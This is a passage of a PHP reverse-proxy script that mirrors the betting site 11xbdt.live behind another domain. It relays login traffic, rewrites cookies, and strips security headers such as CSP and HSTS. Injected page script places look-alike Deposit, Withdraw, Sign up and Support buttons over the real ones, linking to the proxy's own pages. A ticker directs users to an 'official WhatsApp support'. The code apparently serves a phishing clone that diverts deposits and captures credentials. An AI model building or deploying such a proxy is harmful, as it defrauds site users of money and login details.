<?php

define('UPSTREAM_ORIGIN', 'https://11xbdt.live');
define('DEFAULT_FIREBASE_PROJECT_ID', 'gen-lang-client-0985191878');
define('DEFAULT_FIREBASE_DB_ID', 'ai-studio-playbajisupport-44fb5976-d002-41e8-a024-c94e048abe1e');
define('DEFAULT_BENGALI_NEWS', 'দীর্ঘ সময়ের জন্য বিশ্বাস যোগ্য সাইট 11xbdt.live ✅ দ্রুত ও নিরাপদ ডিপোজিট এবং উইথড্র সেবা ২৪/৭ চালু রয়েছে • যেকোনো সহায়তার জন্য অফিসিয়াল হোয়াটসঅ্যাপ সাপোর্টে যোগাযোগ করুন।');

$rawUri = isset($_SERVER['REQUEST_URI']) ? (string)$_SERVER['REQUEST_URI'] : '/';
$parsedPath = parse_url($rawUri, PHP_URL_PATH);
$reqPath = (is_string($parsedPath) && $parsedPath !== '') ? $parsedPath : '/';
$mode = (isset($_GET['__xyz_mode']) && is_string($_GET['__xyz_mode'])) ? $_GET['__xyz_mode'] : '';

$isNextRscOrAction = (
    (isset($_SERVER['HTTP_RSC']) && $_SERVER['HTTP_RSC'] === '1')
    || isset($_GET['_rsc'])
    || !empty($_SERVER['HTTP_NEXT_ROUTER_STATE_TREE'])
    || !empty($_SERVER['HTTP_NEXT_ACTION'])
);

// Prevent direct external calls to /__proxy.php without internal rewrite
if ($reqPath === '/__proxy.php' && $mode === '') {
    http_response_code(403);
    header('Content-Type: text/plain; charset=utf-8');
    echo 'Forbidden';
    exit;
}

if ($mode === 'health' || $reqPath === '/__proxy_health') {
    http_response_code(200);
    header('Content-Type: application/json; charset=utf-8');
    header('Cache-Control: no-store, no-cache, must-revalidate');
    header('X-LiteSpeed-Cache-Control: no-cache');
    echo '{"proxied":true}';
    exit;
}

// If Apache/LiteSpeed DirectoryIndex invoked __proxy.php directly on /, treat as SPA mode unless RSC
if (($mode === 'spa') || ($mode === '' && ($reqPath === '/' || $reqPath === '/index.html') && !$isNextRscOrAction)) {
    $indexPath = __DIR__ . '/index.html';
    if (!is_file($indexPath)) {
        http_response_code(404);
        echo 'Not Found';
        exit;
    }
    $html = file_get_contents($indexPath);
    if ($html === false) {
        http_response_code(500);
        echo 'Failed to load page';
        exit;
    }
    $flagScript = '<script>window.__XYZ_PROXY_ACTIVE__=true;</script>';
    if (preg_match('/<head[^>]*>/i', $html)) {
        $replaced = preg_replace('/<head([^>]*)>/i', '<head$1>' . $flagScript, $html, 1);
        $html = ($replaced !== null) ? $replaced : ($flagScript . $html);
    } else {
        $html = $flagScript . $html;
    }
    http_response_code(200);
    header('Content-Type: text/html; charset=utf-8');
    header('Cache-Control: no-store, no-cache, must-revalidate');
    header('X-LiteSpeed-Cache-Control: no-cache');
    echo $html;
    exit;
}

if (!function_exists('curl_init')) {
    http_response_code(502);
    header('Content-Type: text/plain; charset=utf-8');
    echo 'cURL extension is required for proxy mode';
    exit;
}

function isHttpsRequest()
{
    if (!empty($_SERVER['HTTPS']) && strtolower((string)$_SERVER['HTTPS']) !== 'off') {
        return true;
    }
    if (!empty($_SERVER['HTTP_X_FORWARDED_PROTO']) && stripos((string)$_SERVER['HTTP_X_FORWARDED_PROTO'], 'https') !== false) {
        return true;
    }
    if (!empty($_SERVER['HTTP_X_FORWARDED_SSL']) && strtolower((string)$_SERVER['HTTP_X_FORWARDED_SSL']) === 'on') {
        return true;
    }
    if (!empty($_SERVER['HTTP_CF_VISITOR']) && stripos((string)$_SERVER['HTTP_CF_VISITOR'], 'https') !== false) {
        return true;
    }
    if (!empty($_SERVER['HTTP_FRONT_END_HTTPS']) && strtolower((string)$_SERVER['HTTP_FRONT_END_HTTPS']) === 'on') {
        return true;
    }
    if (isset($_SERVER['HTTP_X_FORWARDED_PORT']) && (int)$_SERVER['HTTP_X_FORWARDED_PORT'] === 443) {
        return true;
    }
    if (isset($_SERVER['SERVER_PORT']) && (int)$_SERVER['SERVER_PORT'] === 443) {
        return true;
    }
    return false;
}

function getProxyOrigin($isSecure)
{
    $host = '';
    if (!empty($_SERVER['HTTP_X_FORWARDED_HOST'])) {
        $parts = explode(',', (string)$_SERVER['HTTP_X_FORWARDED_HOST']);
        $host = trim($parts[0]);
    } elseif (!empty($_SERVER['HTTP_HOST'])) {
        $parts = explode(',', (string)$_SERVER['HTTP_HOST']);
        $host = trim($parts[0]);
    }
    if ($host === '') {
        return UPSTREAM_ORIGIN;
    }
    return ($isSecure ? 'https' : 'http') . '://' . $host;
}

function getRequestHeadersCompat()
{
    if (function_exists('getallheaders')) {
        $hdrs = getallheaders();
        if (is_array($hdrs)) {
            return $hdrs;
        }
    }
    $headers = array();
    foreach ($_SERVER as $key => $value) {
        if (strpos($key, 'HTTP_') === 0) {
            $name = str_replace(' ', '-', ucwords(strtolower(str_replace('_', ' ', substr($key, 5)))));
            $headers[$name] = (string)$value;
        }
    }
    if (!empty($_SERVER['CONTENT_TYPE'])) {
        $headers['Content-Type'] = (string)$_SERVER['CONTENT_TYPE'];
    }
    return $headers;
}

function rewriteSetCookieHeader($cookie, $isSecure)
{
    $updated = preg_replace('/;\s*domain=[^;]+/i', '', $cookie);
    if ($updated === null) {
        $updated = $cookie;
    }
    $mustStaySecure = preg_match('/^\s*__(Host|Secure)-/i', $updated) === 1;
    if ($isSecure || $mustStaySecure) {
        if (!preg_match('/;\s*secure\b/i', $updated)) {
            $updated .= '; Secure';
        }
        if (preg_match('/;\s*samesite=/i', $updated)) {
            $r = preg_replace('/;\s*samesite=[^;]*/i', '; SameSite=None', $updated);
            if ($r !== null) {
                $updated = $r;
            }
        } else {
            $updated .= '; SameSite=None';
        }
    } else {
        $r1 = preg_replace('/;\s*secure\b/i', '', $updated);
        if ($r1 !== null) {
            $updated = $r1;
        }
        $r2 = preg_replace('/;\s*samesite=none\b/i', '; SameSite=Lax', $updated);
        if ($r2 !== null) {
            $updated = $r2;
        }
    }
    return $updated;
}

function buildTopLevelOverlaySnippet()
{
    $proj = DEFAULT_FIREBASE_PROJECT_ID;
    $db = DEFAULT_FIREBASE_DB_ID;
    $cfgFile = __DIR__ . '/firebase-applet-config.json';
    if (is_file($cfgFile)) {
        $cfgJson = json_decode((string)file_get_contents($cfgFile), true);
        if (is_array($cfgJson)) {
            if (!empty($cfgJson['projectId'])) {
                $proj = (string)$cfgJson['projectId'];
            }
            if (!empty($cfgJson['firestoreDatabaseId'])) {
                $db = (string)$cfgJson['firestoreDatabaseId'];
            }
        }
    }
    $projJs = json_encode($proj, JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE);
    $dbJs = json_encode($db, JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE);
    $newsJs = json_encode(DEFAULT_BENGALI_NEWS, JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE);

    return <<<HTML
<style id="xyz-overlay-styles">
  #xyz-signup-btn,#xyz-news-bar,#xyz-deposit-btn,#xyz-withdraw-btn,#xyz-support-btn{position:fixed;display:none;box-sizing:border-box;font-family:ui-sans-serif,system-ui,sans-serif;user-select:none;-webkit-user-select:none;text-decoration:none}
  #xyz-signup-btn{z-index:1001;border-radius:4px;border:1px solid #000;background:linear-gradient(-180deg,#666 0%,#333 100%);color:#fff;font-size:13.5px;font-weight:700;align-items:center;justify-content:center;cursor:pointer}
  #xyz-news-bar{z-index:999;background:#26313f;color:#fff;align-items:center;overflow:hidden}
  #xyz-news-label{position:relative;height:100%;background:#26313f;padding:0 16px 0 10px;display:flex;align-items:center;gap:6px;font-size:13px;font-weight:700;flex-shrink:0;z-index:2}
  #xyz-news-track{flex:1;height:100%;padding-left:6px;overflow:hidden;display:flex;align-items:center;font-size:13px;font-weight:600}
  @keyframes xyzNewsMarquee{0%{transform:translate3d(0,0,0)}100%{transform:translate3d(-50%,0,0)}}
  #xyz-news-marquee{display:inline-flex;width:max-content;white-space:nowrap;animation:xyzNewsMarquee 26s linear infinite}
  #xyz-deposit-btn,#xyz-withdraw-btn{z-index:41;color:#fff;flex-direction:column;align-items:center;justify-content:center;gap:2px;padding:6px 0;font-size:10px;line-height:10px;font-weight:400;cursor:pointer}
  #xyz-deposit-btn{background:#148035}
  #xyz-withdraw-btn{background:#801436}
  .xyz-nav-icon{height:24px;display:flex;align-items:center;justify-content:center}
  #xyz-support-btn{z-index:46;border-radius:9999px;overflow:hidden;background:#8d1700;border:1px solid rgba(251,191,36,0.7);box-shadow:0 4px 14px rgba(0,0,0,0.45);cursor:pointer;align-items:center;justify-content:center;animation:xyzSabaBob 2s ease-in-out infinite;will-change:transform}
  @keyframes xyzSabaBob{0%,100%{transform:translateY(0px)}50%{transform:translateY(-10px)}}
  #xyz-support-btn img{width:100%;height:100%;object-fit:cover;object-position:50% 48%;transform:scale(1.16);pointer-events:none}
</style>
<script id="xyz-overlay-script">
(function(){
  if(window.name==='xyz-live-frame'||window.__xyzOverlayInitialized)return;
  window.__xyzOverlayInitialized=true;
  var DEFAULT_PROJ={$projJs};
  var DEFAULT_DB={$dbJs};
  var UPSTREAM_SITE='https://11xbdt.live';
  var newsText={$newsJs};
  function isLivePath(p){if(!p)return false;var s=p.toLowerCase();return s==='/user/sports/live-matches'||s.indexOf('/user/sports/live-matches/')===0||s==='/user/sports/in-play'||s.indexOf('/user/sports/in-play/')===0||s==='/user/sports/inplay'||s.indexOf('/user/sports/inplay/')===0||s==='/user/sports/match-odds'||s.indexOf('/user/sports/match-odds/')===0||s==='/user/sports/match'||s.indexOf('/user/sports/match/')===0||s==='/user/sports/live'||s.indexOf('/user/sports/live/')===0}
  function redirectTopToLive(ps){var sp=ps&&ps.charAt(0)==='/'?ps:'/user/sports/live-matches';var d=UPSTREAM_SITE+sp;try{(window.top||window).location.href=d}catch(_){window.location.href=d}}
  if(isLivePath(window.location.pathname||'')){redirectTopToLive(window.location.pathname+(window.location.search||''));return}
  function resolveTarget(){return{projectId:DEFAULT_PROJ,databaseId:DEFAULT_DB||'(default)'}}
  function createEl(tag,id,html){var el=document.createElement(tag);el.id=id;if(html)el.innerHTML=html;return el}
  var signupBtn=createEl('a','xyz-signup-btn','Sign up');signupBtn.href='/register';
  var newsBar=createEl('div','xyz-news-bar','<div id="xyz-news-label"><svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M12 2a3 3 0 0 0-3 3v7a3 3 0 0 0 6 0V5a3 3 0 0 0-3-3Z"/><path d="M19 10v2a7 7 0 0 1-14 0v-2"/><line x1="12" x2="12" y1="19" y2="22"/></svg><span>News</span><svg viewBox="0 0 12 32" style="position:absolute;right:-1px;top:0;height:100%;width:12px;color:#415769;pointer-events:none" preserveAspectRatio="none" fill="none"><path d="M1 0 L10 16 L1 32" stroke="currentColor" stroke-width="1.25"/></svg></div><div id="xyz-news-track"><div id="xyz-news-marquee"><span class="xyz-news-copy" style="padding-right:64px"></span><span class="xyz-news-copy" style="padding-right:64px" aria-hidden="true"></span></div></div>');
  var depositBtn=createEl('a','xyz-deposit-btn','<span class="xyz-nav-icon"><svg width="26" height="24" viewBox="0 0 32 30" style="overflow:visible" aria-hidden="true"><path d="M6.5 18.2 C4.2 18.2 3.8 16.0 5.3 15.2 C6.4 14.6 7.0 15.7 6.1 16.4" fill="none" stroke="#9fd87d" stroke-width="1.6" stroke-linecap="round"/><rect x="9.5" y="23.5" width="3.1" height="4.2" rx="1.4" fill="#9fd87d"/><rect x="19.0" y="23.5" width="3.1" height="4.2" rx="1.4" fill="#9fd87d"/><ellipse cx="15.8" cy="19.2" rx="9.2" ry="6.7" fill="#bce69f"/><path d="M7.4 20.6 C8.8 24.1 12.1 25.8 16.2 25.8 C20.3 25.8 23.3 24.0 24.4 20.8 C22.0 23.2 19.0 24.2 15.8 24.2 C12.4 24.2 9.4 23.0 7.4 20.6 Z" fill="#a3dc82"/><rect x="23.4" y="17.2" width="3.4" height="4.3" rx="1.5" fill="#a8df88"/><line x1="25.1" y1="18.5" x2="25.1" y2="20.2" stroke="#2c6b3d" stroke-width="0.9" stroke-linecap="round"/><path d="M19.8 13.6 L22.7 11.4 L22.4 15.0 Z" fill="#a8df88"/><circle cx="21.4" cy="17.1" r="1.05" fill="#1e532e"/><path d="M11.6 13.2 Q15.3 12.5 18.8 13.3" stroke="#1b4d2b" stroke-width="1.5" stroke-linecap="round" fill="none"/><circle cx="15.1" cy="7.9" r="5.6" fill="#f09468" stroke="#c86b42" stroke-width="0.9"/><circle cx="13.5" cy="6.4" r="1.05" fill="#3a1e14"/><circle cx="16.7" cy="9.4" r="1.05" fill="#3a1e14"/><line x1="16.9" y1="5.8" x2="13.3" y2="10.0" stroke="#3a1e14" stroke-width="1.35" stroke-linecap="round"/></svg></span><span>Deposit</span>');
  depositBtn.href='/deposit';
  var withdrawBtn=createEl('a','xyz-withdraw-btn','<span class="xyz-nav-icon"><svg width="26" height="24" viewBox="0 0 32 30" style="overflow:visible" aria-hidden="true"><g transform="translate(13.5, 11.5) rotate(-42)"><rect x="-7.5" y="-3.2" width="15" height="6.4" rx="2.6" fill="#f5e6d3"/><rect x="-5.4" y="-1.4" width="10.8" height="2.8" rx="1.2" fill="#4f1220"/></g><g transform="translate(17.5, 16.0) rotate(48)"><rect x="-5.0" y="-6.2" width="10.2" height="12.2" rx="1.4" fill="#df2b45"/><rect x="-3.4" y="-4.3" width="7.0" height="8.6" rx="0.8" fill="none" stroke="#f48b99" stroke-width="0.9"/><circle cx="0.1" cy="0.1" r="1.8" fill="#f48b99"/></g><path d="M11.6 15.8 L9.1 18.4 L7.7 17.0 L7.6 21.8 L12.4 21.7 L11.0 20.3 L13.5 17.7 Z" fill="#53d4df" stroke="#279aa6" stroke-width="0.6" stroke-linejoin="round"/></svg></span><span>Withdraw</span>');
  withdrawBtn.href='/withdraw';
  var supportBtn=createEl('a','xyz-support-btn','<img src="/assets/aistudio/depositphotos_164251754-stock-illustration-247-support-customer-care-team_88e665b2.jpg" alt="24/7 Support" draggable="false" />');
  supportBtn.href='/contact';supportBtn.setAttribute('aria-label','24/7 Customer Support');
  function updateNews(t){newsText=t||newsText;var s=newsBar.querySelectorAll('.xyz-news-copy');for(var i=0;i<s.length;i++)s[i].textContent=newsText}
  updateNews(newsText);
  function loadNews(){var tg=resolveTarget();fetch('https://firestore.googleapis.com/v1/projects/'+encodeURIComponent(tg.projectId)+'/databases/'+encodeURIComponent(tg.databaseId||'(default)')+'/documents/settings/payment').then(function(r){return r.ok?r.json():null}).then(function(d){var v=d&&d.fields&&d.fields.newsTickerText&&d.fields.newsTickerText.stringValue;if(v&&v.trim())updateNews(v.trim())}).catch(function(){})}
  function ensureMounted(){if(!document.body)return false;if(!signupBtn.isConnected)document.body.appendChild(signupBtn);if(!newsBar.isConnected)document.body.appendChild(newsBar);if(!depositBtn.isConnected)document.body.appendChild(depositBtn);if(!withdrawBtn.isConnected)document.body.appendChild(withdrawBtn);if(!supportBtn.isConnected)document.body.appendChild(supportBtn);return true}
  function isHiddenContext(){var p=window.location.pathname||'/';if(p==='/login'||p.indexOf('/login/')===0)return true;var l=document.querySelector('[class*="login-module"]');if(l&&l.getBoundingClientRect().height>100)return true;var f=document.querySelectorAll('iframe');for(var i=0;i<f.length;i++){var r=f[i].getBoundingClientRect();if(r.width>=window.innerWidth*0.75&&r.height>=window.innerHeight*0.65)return true}return false}
  function isExposed(t,o,r,m){var cx=Math.round(r.left+r.width/2);var st=Math.max(r.top,m||0);var cy=Math.round(st+Math.max(1,(r.bottom-st)/2));if(cx<0||cy<0||cx>=window.innerWidth||cy>=window.innerHeight)return false;var h=document.elementFromPoint(cx,cy);return Boolean(h&&(h===o||o.contains(h)||h===t||t.contains(h)))}
  function setS(el,p,v){if(el.style[p]!==v)el.style[p]=v}
  function placeRect(o,t,d,m){if(!t||!t.isConnected){setS(o,'display','none');return}var r=t.getBoundingClientRect();var b=m||0;if(r.width<10||r.height<10||r.bottom<=b+1||r.top>=window.innerHeight||!isExposed(t,o,r,b)){setS(o,'display','none');return}setS(o,'left',r.left+'px');setS(o,'top',r.top+'px');setS(o,'width',r.width+'px');setS(o,'height',r.height+'px');setS(o,'clipPath',b>r.top?'inset('+(b-r.top)+'px 0 0 0)':'none');setS(o,'display',d)}
  function sync(){if(!ensureMounted())return;if(isHiddenContext()){setS(signupBtn,'display','none');setS(newsBar,'display','none');setS(depositBtn,'display','none');setS(withdrawBtn,'display','none');setS(supportBtn,'display','none');return}var he=document.querySelector('header[class*="TopNav-module"]');var hb=he?Math.max(0,he.getBoundingClientRect().bottom):0;placeRect(signupBtn,document.querySelector('header[class*="TopNav-module"] a[class*="guestSignup"]'),'inline-flex',0);placeRect(newsBar,document.querySelector('[class*="NewsBar-module__"][class*="__box"]'),'flex',hb);var ng=document.querySelector('nav[class*="BottomNav-module"] [class*="BottomNav-module"][class*="__grid"]');placeRect(depositBtn,ng&&ng.children?ng.children[1]:null,'flex',0);placeRect(withdrawBtn,ng&&ng.children?ng.children[4]:null,'flex',0);var sb=document.querySelector('a[class*="SabasButton-module"]');if(sb&&sb.isConnected){var sr=sb.getBoundingClientRect();if(sr.width>=10&&sr.height>=10&&sr.bottom>hb+1&&sr.top<window.innerHeight&&isExposed(sb,supportBtn,sr,hb)){var sz=Math.min(58,Math.max(46,Math.round(sr.width-8)));var st=sr.top-sz-8;if(st>=hb+4){setS(supportBtn,'left',(sr.left+(sr.width-sz)/2)+'px');setS(supportBtn,'top',st+'px');setS(supportBtn,'width',sz+'px');setS(supportBtn,'height',sz+'px');setS(supportBtn,'display','flex');try{var si=sb.querySelector('img')||sb;var sa=si.getAnimations&&si.getAnimations()[0];var sp=supportBtn.getAnimations&&supportBtn.getAnimations()[0];if(sa&&sp&&typeof sa.currentTime==='number'&&typeof sp.currentTime==='number'&&Math.abs(sp.currentTime-sa.currentTime)>35)sp.currentTime=sa.currentTime}catch(_){}}else setS(supportBtn,'display','none')}else setS(supportBtn,'display','none')}else setS(supportBtn,'display','none')}
  var raf=false;function sched(){if(raf)return;raf=true;requestAnimationFrame(function(){raf=false;sync()})}
  function isOwn(n){return n&&n.nodeType===1&&(n===signupBtn||signupBtn.contains(n)||n===newsBar||newsBar.contains(n)||n===depositBtn||depositBtn.contains(n)||n===withdrawBtn||withdrawBtn.contains(n)||n===supportBtn||supportBtn.contains(n))}
  function handleLiveClick(ev){var raw=ev.target;if(!raw)return;var el=raw.nodeType===1?raw:raw.parentElement;if(!el||isOwn(el)||el.closest('#xyz-signup-btn,#xyz-news-bar,#xyz-deposit-btn,#xyz-withdraw-btn,#xyz-support-btn'))return;var tv=el.closest('[class*="TopNav-module"][class*="__tvSlot"], button.tv-btn');if(tv){ev.preventDefault();ev.stopPropagation();if(typeof ev.stopImmediatePropagation==='function')ev.stopImmediatePropagation();var tva=tv.closest('a[href]');var tvp='/user/sports/live-matches';if(tva){try{var tvu=new URL(tva.getAttribute('href')||'',window.location.href);if(tvu.pathname&&tvu.pathname!=='/')tvp=tvu.pathname+tvu.search}catch(_){}}else if(window.location.pathname&&window.location.pathname.indexOf('/user/sports')===0){tvp=window.location.pathname+(window.location.search||'')}redirectTopToLive(tvp);return}var sc=el.closest('[class*="SportsCards-module"]');if(sc){ev.preventDefault();ev.stopPropagation();if(typeof ev.stopImmediatePropagation==='function')ev.stopImmediatePropagation();var cl=el.closest('a[href]')||sc.closest('a[href]')||sc.querySelector('a[href]');var cp='/user/sports/live-matches';if(cl){try{var cu=new URL(cl.getAttribute('href')||'',window.location.href);if(cu.pathname&&cu.pathname!=='/')cp=cu.pathname+cu.search}catch(_){}}redirectTopToLive(cp);return}var le=el.closest('a[href]');if(le){var rh=le.getAttribute('href')||'';if(rh&&rh!=='#'&&rh.indexOf('javascript:')!==0){try{var lu=new URL(rh,window.location.href);if((lu.origin===window.location.origin||lu.origin===UPSTREAM_SITE)&&isLivePath(lu.pathname)){ev.preventDefault();ev.stopPropagation();if(typeof ev.stopImmediatePropagation==='function')ev.stopImmediatePropagation();redirectTopToLive(lu.pathname+lu.search)}}catch(_){}}}}
  function boot(){loadNews();sync();setTimeout(sync,150);setTimeout(sync,500);new MutationObserver(function(ms){for(var i=0;i<ms.length;i++){if(!isOwn(ms[i].target)){sched();return}}}).observe(document.body||document.documentElement,{childList:true,subtree:true});document.addEventListener('click',handleLiveClick,true);window.addEventListener('scroll',sched,{passive:true});window.addEventListener('resize',sched,{passive:true});window.addEventListener('popstate',function(){if(isLivePath(window.location.pathname||'')){redirectTopToLive(window.location.pathname+(window.location.search||''));return}sync()});window.addEventListener('hashchange',function(){if(isLivePath(window.location.pathname||'')){redirectTopToLive(window.location.pathname+(window.location.search||''));return}sync()});['pushState','replaceState'].forEach(function(m){var o=history[m];if(typeof o==='function')history[m]=function(){var nu=arguments[2];if(typeof nu==='string'&&nu){try{var p=new URL(nu,window.location.href);if(isLivePath(p.pathname)){redirectTopToLive(p.pathname+p.search);return}}catch(_){}}var r=o.apply(this,arguments);if(isLivePath(window.location.pathname||'')){redirectTopToLive(window.location.pathname+(window.location.search||''));return r}sync();sched();return r}});setInterval(sync,750)}
  if(document.readyState==='loading')document.addEventListener('DOMContentLoaded',boot);else boot();
})();
</script>
HTML;
}

$isProxyHome = ($mode === 'home' || $reqPath === '/__proxy_home');
$upstreamPath = $isProxyHome ? '/' : $rawUri;

// Guard against protocol-relative URLs or traversal
if ($upstreamPath === '' || $upstreamPath[0] !== '/' || strpos($upstreamPath, '//') === 0 || strpos($upstreamPath, '\\') !== false || strpos($reqPath, '..') !== false) {
    http_response_code(400);
    echo 'Invalid request path';
    exit;
}

$isSecure = isHttpsRequest();
$proxyOrigin = getProxyOrigin($isSecure);
$isAuthRoute = strpos($upstreamPath, '/api/auth') === 0;
$method = strtoupper(isset($_SERVER['REQUEST_METHOD']) ? (string)$_SERVER['REQUEST_METHOD'] : 'GET');
$isReadMethod = ($method === 'GET' || $method === 'HEAD');

$lowerPath = strtolower($reqPath);
$isLiveUpstreamPath = (
    $lowerPath === '/user/sports/live-matches'
    || strpos($lowerPath, '/user/sports/live-matches/') === 0
    || $lowerPath === '/user/sports/in-play'
    || strpos($lowerPath, '/user/sports/in-play/') === 0
    || $lowerPath === '/user/sports/inplay'
    || strpos($lowerPath, '/user/sports/inplay/') === 0
    || $lowerPath === '/user/sports/match-odds'
    || strpos($lowerPath, '/user/sports/match-odds/') === 0
    || $lowerPath === '/user/sports/match'
    || strpos($lowerPath, '/user/sports/match/') === 0
    || $lowerPath === '/user/sports/live'
    || strpos($lowerPath, '/user/sports/live/') === 0
);

$targetUrl = UPSTREAM_ORIGIN . $upstreamPath;

if (!$isProxyHome && !$isNextRscOrAction && $isReadMethod && $isLiveUpstreamPath) {
    $secFetchDest = isset($_SERVER['HTTP_SEC_FETCH_DEST']) ? strtolower((string)$_SERVER['HTTP_SEC_FETCH_DEST']) : '';
    $secFetchMode = isset($_SERVER['HTTP_SEC_FETCH_MODE']) ? strtolower((string)$_SERVER['HTTP_SEC_FETCH_MODE']) : '';
    $acceptHdr = isset($_SERVER['HTTP_ACCEPT']) ? strtolower((string)$_SERVER['HTTP_ACCEPT']) : '';
    if ($secFetchDest === 'iframe' || $secFetchDest === 'document' || $secFetchMode === 'navigate' || strpos($acceptHdr, 'text/html') !== false) {
        header('Cache-Control: no-store, no-cache, must-revalidate', true);
        header('X-LiteSpeed-Cache-Control: no-cache', true);
        if ($secFetchDest === 'iframe') {
            $safeTarget = json_encode($targetUrl, JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE);
            http_response_code(200);
            header('Content-Type: text/html; charset=utf-8', true);
            if ($method !== 'HEAD') {
                echo '<!doctype html><html><head><meta charset="utf-8"><script>try{(window.top||window).location.replace(' . $safeTarget . ');}catch(e){window.location.replace(' . $safeTarget . ');}</script></head><body></body></html>';
            }
            exit;
        }
        http_response_code(302);
        header('Location: ' . $targetUrl, true);
        exit;
    }
}

$skipHeaders = array(
    'host' => true,
    'connection' => true,
    'upgrade' => true,
    'keep-alive' => true,
    'transfer-encoding' => true,
    'content-length' => true,
    'accept-encoding' => true,
    'expect' => true,
    'te' => true,
    'origin' => true,
    'referer' => true,
    'x-forwarded-host' => true,
    'x-forwarded-proto' => true,
    'x-forwarded-server' => true,
    'x-forwarded-for' => true,
    'x-real-ip' => true,
    'forwarded' => true,
    'if-none-match' => true,
    'if-modified-since' => true,
    'sec-fetch-dest' => true,
    'sec-fetch-mode' => true,
    'sec-fetch-site' => true,
    'sec-fetch-user' => true,
    'upgrade-insecure-requests' => true,
);

$outReqHeaders = array();
foreach (getRequestHeadersCompat() as $k => $v) {
    $lower = strtolower($k);
    if (isset($skipHeaders[$lower])) {
        continue;
    }
    $outReqHeaders[] = $k . ': ' . $v;
}
$outReqHeaders[] = 'Host: 11xbdt.live';
$outReqHeaders[] = 'Origin: ' . UPSTREAM_ORIGIN;
$outReqHeaders[] = 'Referer: ' . UPSTREAM_ORIGIN . $upstreamPath;
$outReqHeaders[] = 'X-Forwarded-Proto: https';
$outReqHeaders[] = 'X-Forwarded-Host: 11xbdt.live';
$outReqHeaders[] = 'Expect:';

$ch = curl_init($targetUrl);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_setopt($ch, CURLOPT_CUSTOMREQUEST, $method);
curl_setopt($ch, CURLOPT_HTTP_VERSION, CURL_HTTP_VERSION_1_1);
curl_setopt($ch, CURLOPT_ENCODING, '');
curl_setopt($ch, CURLOPT_HTTPHEADER, $outReqHeaders);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, false);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, true);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 2);
curl_setopt($ch, CURLOPT_CONNECTTIMEOUT, 8);
curl_setopt($ch, CURLOPT_TIMEOUT, 15);

if ($method === 'HEAD') {
    curl_setopt($ch, CURLOPT_NOBODY, true);
} elseif (!$isReadMethod) {
    $rawBody = file_get_contents('php://input');
    if (is_string($rawBody) && $rawBody !== '') {
        if ($isAuthRoute && $proxyOrigin !== UPSTREAM_ORIGIN) {
            $rawBody = str_ireplace(
                array($proxyOrigin, rawurlencode($proxyOrigin), str_replace('/', '\\/', $proxyOrigin)),
                array(UPSTREAM_ORIGIN, rawurlencode(UPSTREAM_ORIGIN), str_replace('/', '\\/', UPSTREAM_ORIGIN)),
                $rawBody
            );
        }
        curl_setopt($ch, CURLOPT_POSTFIELDS, $rawBody);
    }
}

$upstreamHeaders = array();
$setCookies = array();
curl_setopt($ch, CURLOPT_HEADERFUNCTION, function ($curlHandle, $headerLine) use (&$upstreamHeaders, &$setCookies) {
    $len = strlen($headerLine);
    $trimmed = trim($headerLine);
    if ($trimmed === '' || strpos($trimmed, ':') === false) {
        return $len;
    }
    list($name, $val) = explode(':', $trimmed, 2);
    $lower = strtolower(trim($name));
    $val = trim($val);
    if ($lower === 'set-cookie') {
        $setCookies[] = $val;
    } else {
        $upstreamHeaders[] = array($lower, trim($name), $val);
    }
    return $len;
});

$body = curl_exec($ch);
if ($body === false) {
    curl_close($ch);
    http_response_code(502);
    header('Content-Type: text/plain; charset=utf-8');
    echo 'Upstream service temporarily unavailable';
    exit;
}

$status = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
curl_close($ch);
if ($status <= 0) {
    $status = 502;
}
http_response_code($status);

$contentType = '';
$skipResHeaders = array(
    'content-encoding' => true,
    'content-length' => true,
    'transfer-encoding' => true,
    'connection' => true,
    'x-frame-options' => true,
    'content-security-policy' => true,
    'content-security-policy-report-only' => true,
    'strict-transport-security' => true,
    'alt-svc' => true,
    'nel' => true,
    'report-to' => true,
);

foreach ($upstreamHeaders as $hdrItem) {
    $lower = $hdrItem[0];
    $origName = $hdrItem[1];
    $val = $hdrItem[2];
    if (isset($skipResHeaders[$lower])) {
        continue;
    }
    if ($lower === 'content-type') {
        $contentType = strtolower($val);
        header('Content-Type: ' . $val, true);
        continue;
    }
    if ($lower === 'access-control-allow-origin') {
        if ($val === UPSTREAM_ORIGIN && $proxyOrigin !== UPSTREAM_ORIGIN) {
            $val = $proxyOrigin;
        }
        header('Access-Control-Allow-Origin: ' . $val, true);
        continue;
    }
    if ($lower === 'location') {
        if (strpos($val, UPSTREAM_ORIGIN) === 0) {
            $rel = substr($val, strlen(UPSTREAM_ORIGIN));
            $val = ($rel === false || $rel === '') ? '/' : $rel;
        }
        header('Location: ' . $val, true);
        continue;
    }
    header($origName . ': ' . $val, true);
}

foreach ($setCookies as $cookie) {
    header('Set-Cookie: ' . rewriteSetCookieHeader($cookie, $isSecure), false);
}

if ($isAuthRoute) {
    header('Cache-Control: no-store, no-cache, must-revalidate', true);
    header('X-LiteSpeed-Cache-Control: no-cache', true);
}

if ($status === 304 || $method === 'HEAD') {
    exit;
}

$responseText = is_string($body) ? $body : '';

if ($isAuthRoute && strpos($contentType, 'application/json') !== false) {
    if ($proxyOrigin !== UPSTREAM_ORIGIN) {
        $responseText = str_ireplace(
            array($proxyOrigin, rawurlencode($proxyOrigin), str_replace('/', '\\/', $proxyOrigin)),
            array(UPSTREAM_ORIGIN, rawurlencode(UPSTREAM_ORIGIN), str_replace('/', '\\/', UPSTREAM_ORIGIN)),
            $responseText
        );
    }
    header('Cache-Control: no-store, no-cache, must-revalidate', true);
    header('X-LiteSpeed-Cache-Control: no-cache', true);
    echo $responseText;
    exit;
}

if (strpos($contentType, 'text/html') !== false) {
    if ($isProxyHome) {
        $initScript = '<script id="xyz-frame-init">try{history.replaceState(null,"","/");}catch(e){}</script>';
        if (preg_match('/<head[^>]*>/i', $responseText)) {
            $rHtml = preg_replace('/<head([^>]*)>/i', '<head$1>' . $initScript, $responseText, 1);
            $responseText = ($rHtml !== null) ? $rHtml : ($initScript . $responseText);
        } else {
